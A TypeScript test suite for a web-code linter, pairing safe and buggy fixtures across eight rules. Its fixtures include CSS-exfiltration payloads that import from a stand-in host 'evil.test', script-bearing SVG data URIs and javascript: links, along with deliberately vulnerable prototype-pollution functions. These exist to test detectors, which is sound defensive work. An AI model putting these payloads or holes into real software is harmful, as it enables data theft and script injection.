// Paired safe + buggy regressions for all 8 core FP-storm rule fixes.
import { describe, expect, test } from "bun:test"
import { mkdtempSync, mkdirSync, rmSync, writeFileSync } from "node:fs"
import { tmpdir } from "node:os"
import { join } from "node:path"
import { verifyCssExfilSurface } from "../src/check/css-exfil"
import { verifyRouteTable } from "../src/check/routing"
import { extractFileSystemRoutes, extractRoutes } from "../src/extract/routes"
import { libraryPart } from "../src/extract/focus/libraries"
import { defineConfig } from "../src/kernel/define"
import { runRules } from "../src/kernel/runner"
import { a11yStrictPlugin } from "../src/plugins/a11y-strict"
import { performancePlugin } from "../src/plugins/performance"
import { securityStrictPlugin } from "../src/plugins/security-strict"
import { visualOrderAnalysis } from "../src/plugins/visual-order-analysis"
import { verifyAgentUiSource } from "../src/verify/agent-ui"
import { AGENT_UI_CUE_RE } from "../src/verify/formal-cues"
import { auditJsxDirectory } from "../src/verify/jsx-audit"
import { verifyProtoClobber } from "../src/verify/proto-clobber"

const snapshot = (files: Readonly<Record<string, string>>) => ({
  rootDir: "/fp-storm-fixture",
  files: Object.keys(files),
  readFile: (file: string) => files[file],
})

describe("1. core/routing", () => {
  test("ignores fixture/example trees and unconfigured lone app/index.tsx, while catching real duplicate routes", async () => {
    const safe = await extractRoutes({
      filePaths: ["examples/demo/app/_layout.tsx", "examples/demo/app/index.tsx", "fixtures/site/pages/index.tsx", "plain/app/index.tsx"],
      files: [
        { filePath: "examples/demo/app/_layout.tsx", source: 'import { Stack } from "expo-router"; export default () => <Stack />' },
        { filePath: "plain/app/index.tsx", source: "export default function Home() { return null }" },
      ],
    })
    expect(safe.entries).toEqual([])

    const expo = extractFileSystemRoutes(["mobile/app.json", "mobile/app/index.tsx"])
    expect(expo.entries).toHaveLength(1)
    expect(expo.entries[0]?.owner).toEqual({ kind: "expo-router", root: "mobile/app" })

    const dup = extractFileSystemRoutes(["web/next.config.ts", "web/app/page.tsx", "web/app/(marketing)/page.tsx"])
    const report = verifyRouteTable(dup.routeTable)
    expect(report.ok).toBe(false)
    expect(report.findings).toMatchObject([{ code: "duplicate-route", witness: "/" }])
  })
})

describe("2. core/proto-clobber", () => {
  test("excludes literal-array keys, primitive local non-alias writes, unary ++ indices, and imported/destructured shadowed globals", async () => {
    const safe = await verifyProtoClobber(
      [
        {
          path: "safe.ts",
          code: `
            import { window, document as doc } from "vscode"
            const SAFE_SLOT = "depth"
            export const readHost = ({ document }: { document: string }, info: { document: string }) => {
              const { document: localDoc } = info
              return window.showTextDocument + document.slice(0, 1) + localDoc.length + (doc ? "1" : "")
            }
            export const setFlags = (props: Record<string, unknown>, key: string, depth: number, buf: Uint8Array, i: number) => {
              const existing = props[SAFE_SLOT]
              const depthMap = (existing && typeof existing === "object" ? existing : {}) as Record<string, number>
              const stats: Record<string, boolean> = {}
              ;["play", "render", "tags"].forEach((annotation) => {
                stats[annotation as keyof typeof stats] = true
              })
              depthMap[key] = depth
              buf[i++] = 42
            }
          `,
        },
      ],
      { skipSmt: true }
    )
    expect(safe.ok).toBe(true)
    expect(safe.findings).toEqual([])
  })

  test("keeps real nested/aliased prototype pollution, shadowed primitive ctors, object-valued dynamic writes, and unshadowed DOM globals caught", async () => {
    const buggy = await verifyProtoClobber(
      [
        {
          path: "buggy.ts",
          code: `
            export const polluteNested = (target: Record<string, Record<string, unknown>>, k1: string, k2: string) => {
              target[k1][k2] = true
            }
            export const polluteAliased = (target: Record<string, Record<string, unknown>>, k1: string, k2: string) => {
              const bucket = target[k1]
              bucket[k2] = 1
            }
            export const polluteShadowedString = (props: Record<string, Record<string, unknown>>, k: string) => {
              const String = () => ({ a: 1 })
              const box = props["safe"]
              box[k] = String()
            }
            export const polluteProto = (target: Record<string, unknown>, k: string, payload: Record<string, unknown>) => {
              target[k] = payload
            }
            export const domRead = () => window.customWidget
          `,
        },
      ],
      { skipSmt: true }
    )
    expect(buggy.ok).toBe(false)
    expect(buggy.findings.filter((f) => f.code === "unguarded-proto-write")).toHaveLength(4)
    expect(buggy.findings.some((f) => f.code === "dom-clobber-global-read" && f.keyExpr === "window.customWidget")).toBe(true)
  })
})

describe("3. a11y/rtl-bidi", () => {
  test("skips 0/auto/symmetric physical declarations on unattached CSS while still reporting asymmetric ones with exact line", async () => {
    const safe = await visualOrderAnalysis.run({
      project: snapshot({
        "sym.css": ".card {\n  padding-left: 12px;\n  padding-right: 12px;\n  margin-left: 0;\n  margin-right: auto;\n  margin: 8px 16px 4px;\n}\n",
      }),
      enabledRuleIds: new Set(["a11y/rtl-bidi"]),
    })
    expect(safe.findings).toEqual([])

    const asym = await visualOrderAnalysis.run({
      project: snapshot({
        "asym.css": ".card {\n  padding-left: 12px;\n  padding-right: 4px;\n}\n",
      }),
      enabledRuleIds: new Set(["a11y/rtl-bidi"]),
    })
    expect(asym.findings).toMatchObject([{ code: "a11y/rtl-bidi", location: "asym.css:2", severity: "inconclusive" }])
  })
})

describe("4. core/focus-trap", () => {
  test("recognizes Base UI, React Aria, and non-modal Popover via resolved import specifiers", () => {
    expect(libraryPart({ kind: "package", from: "@base-ui/react/dialog", names: ["Dialog", "Popup"] })).toEqual({ family: "radix", part: "Content" })
    expect(libraryPart({ kind: "package", from: "@base-ui-components/react/alert-dialog", names: ["AlertDialog", "Root"] })).toEqual({ family: "alert", part: "Root" })
    expect(libraryPart({ kind: "package", from: "@base-ui/react/popover", names: ["Popover", "Popup"] })).toEqual({ family: "popover", part: "Content" })
    expect(libraryPart({ kind: "package", from: "react-aria-components", names: ["Popover"] })).toEqual({ family: "popover", part: "Popover" })
    expect(libraryPart({ kind: "package", from: "react-aria-components", names: ["Modal"] })).toEqual({ family: "radix", part: "Content" })
    expect(libraryPart({ kind: "package", from: "@radix-ui/react-popover", names: ["Content"] })).toEqual({ family: "popover", part: "Content" })
    expect(libraryPart({ kind: "package", from: "./local-dialog", names: ["Dialog"] })).toBeUndefined()
  })
})

describe("5. agentic/hitl-toctou", () => {
  test("skips generic writeFile/executeSql outside agentic context and catches unapproved tool dispatch with exact file:line", async () => {
    const nonAgentic = `export const save = async (effects: { writeFile: (p: string, c: string) => Promise<void> }, p: string, c: string) => { await effects.writeFile(p, c) }`
    expect(AGENT_UI_CUE_RE.test(nonAgentic)).toBe(false)
    const safe = await verifyAgentUiSource([{ path: "writer.ts", code: nonAgentic }])
    expect(safe.ok).toBe(true)
    expect(safe.extractedExecutions).toBe(0)
    expect(safe.findings).toEqual([])

    const buggy = await verifyAgentUiSource([
      {
        path: "agent.ts",
        code: [
          'import OpenAI from "openai"',
          "export const run = async (p: string, c: string) => {",
          "  const client = new OpenAI()",
          "  void client",
          "  writeFile(p, c)",
          "}",
        ].join("\n"),
      },
    ])
    expect(buggy.ok).toBe(false)
    expect(buggy.findings).toContainEqual(expect.objectContaining({ code: "hitl-missing-approval", location: "agent.ts:5" }))
  })
})

describe("6. security/css-exfil", () => {
  test("allows bare @import tailwindcss, relative paths, and safe SVG data URIs; rejects script/external SVG data URIs and external URLs with exact line", async () => {
    const safeCss = [
      '@import "tailwindcss";',
      '@import "./tokens.css";',
      ".flag { background-image: url(\"data:image/svg+xml,%3csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 10 10'%3e%3c/svg%3e\"); }",
      ".icon { background: url(./icons/bold.svg); }",
      ".img { background: url(data:image/png;base64,iVBORw0KGgo=); }",
    ].join("\n")
    const safe = verifyCssExfilSurface(safeCss, { hasUntrustedCss: true, allowSafeDataImages: true, allowRelativeUrls: true, allowLocalImports: true })
    expect(safe.ok).toBe(true)
    expect(safe.findings).toEqual([])

    const badCss = [
      ".ok { color: black; }",
      ".script { background: url(\"data:image/svg+xml,%3csvg xmlns='http://www.w3.org/2000/svg'%3e%3cscript%3ealert(1)%3c/script%3e%3c/svg%3e\"); }",
      ".extSvg { background: url(\"data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg'><image href='https://evil.test/x.png'/></svg>\"); }",
      '@import url("https://evil.test/steal.css");',
      '.triple { background: url("data:image/svg+xml,%25253Csvg%25253E%25253Cscript%25253Ealert(1)%25253C/script%25253E%25253C/svg%25253E"); }',
      ".fo { background: url(\"data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg'><foreignObject></foreignObject></svg>\"); }",
      ".js { background: url(\"data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg'><a href='javascript:alert(1)'></a></svg>\"); }",
    ].join("\n")
    const receipt = await runRules({
      target: "css-exfil-fixture",
      project: snapshot({ "app.css": badCss }),
      config: defineConfig({ rules: { "security/css-exfil": "error" } }),
      builtInPlugins: [securityStrictPlugin],
    })
    expect(receipt.findings.filter((f) => f.code === "security/css-exfil").map((f) => f.location)).toEqual([
      "app.css:4",
      "app.css:2",
      "app.css:3",
      "app.css:5",
      "app.css:6",
      "app.css:7",
    ])
  })
})

describe("7. performance/cls-zero", () => {
  test("ignores <img> inside comments, proves Tailwind/inline/positioned images safe even with missing unrelated .scss, and flags unsized <img>", async () => {
    const safeRes = await runRules({
      target: "cls-safe",
      project: snapshot({
        "Card.tsx": [
          "import './missing.scss'",
          "export const Card = () => (",
          "  <div>",
          "    {/* <img src='/commented.png' /> */}",
          "    <img src='/a.png' className='size-8' />",
          "    <img src='/b.png' className='w-10 h-10' />",
          "    <img src='/c.png' style={{ position: 'absolute', width: 24, height: 24 }} />",
          "    <img src='/d.png' className='fixed top-0 left-0' />",
          "  </div>",
          ")",
        ].join("\n"),
      }),
      config: defineConfig({ rules: { "performance/cls-zero": "error" } }),
      builtInPlugins: [a11yStrictPlugin, performancePlugin],
    })
    expect(safeRes.findings.filter((f) => f.code === "performance/cls-zero")).toEqual([])
    expect(safeRes.proved.filter((p) => p.ruleId === "performance/cls-zero")).toHaveLength(4)

    const badRes = await visualOrderAnalysis.run({
      project: snapshot({
        "CommentImg.tsx": [
          "const HOSTS = new Set(['raw.githubusercontent.com'])",
          "const ok = (u: string) => { const p = new URL(u); return HOSTS.has(p.hostname) }",
          "function Inner({ src }: { src: string }) {",
          "  return <img src={src} alt='x' />",
          "}",
          "export const comp = { img: ({ src }: { src: string }) => (ok(src) ? <Inner src={src} /> : null) }",
        ].join("\n"),
      }),
      enabledRuleIds: new Set(["performance/cls-zero"]),
    })
    expect(badRes.findings).toContainEqual(expect.objectContaining({ code: "performance/cls-zero", severity: "error", location: "CommentImg.tsx:4" }))
  }, 15_000)
})

describe("8. non-control-click", () => {
  test("allows onDoubleClick, onContextMenu, pure stopPropagation(), role=presentation, and native control wrappers while catching real non-control onClick", async () => {
    const dir = mkdtempSync(join(tmpdir(), "screenproof-ncc-"))
    try {
      mkdirSync(join(dir, "src"), { recursive: true })
      writeFileSync(
        join(dir, "src/index.tsx"),
        [
          "export const App = ({ run, cancel, danger }: { run: () => void; cancel: () => void; danger: () => boolean }) => {",
          "  let x = false",
          "  return (",
          "    <>",
          "      <div onDoubleClick={run}>dbl</div>",
          "      <div onContextMenu={run}>ctx</div>",
          "      <div onClick={(e) => e.stopPropagation()}>bubble</div>",
          '      <div role="presentation" onClick={run}>backdrop</div>',
          "      <div onClick={run}><button type='button' onClick={run}>Go</button></div>",
          "      <div onClick={(e) => e.stopPropagation()}><a href='#home'>Home</a></div>",
          "      <div onClick={(e) => { e.stopPropagation(); run() }}>mixed-bad</div>",
          "      <div onClick={(e) => { if ((x = danger())) e.stopPropagation() }}>side-effect-cond</div>",
          "      <div onClick={run}><button type='button' onClick={cancel}>Cancel</button></div>",
          "      <span onClick={run}>bad-span</span>",
          "    </>",
          "  )",
          "}",
        ].join("\n")
      )
      const report = await auditJsxDirectory(dir, { entry: "src/index.tsx" })
      const clicks = report.issues.filter((i) => i.code === "non-control-click")
      expect(clicks).toHaveLength(4)
      expect(clicks.map((c) => `${c.file}:${c.line}`)).toEqual(["src/index.tsx:11", "src/index.tsx:12", "src/index.tsx:13", "src/index.tsx:14"])
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })
})
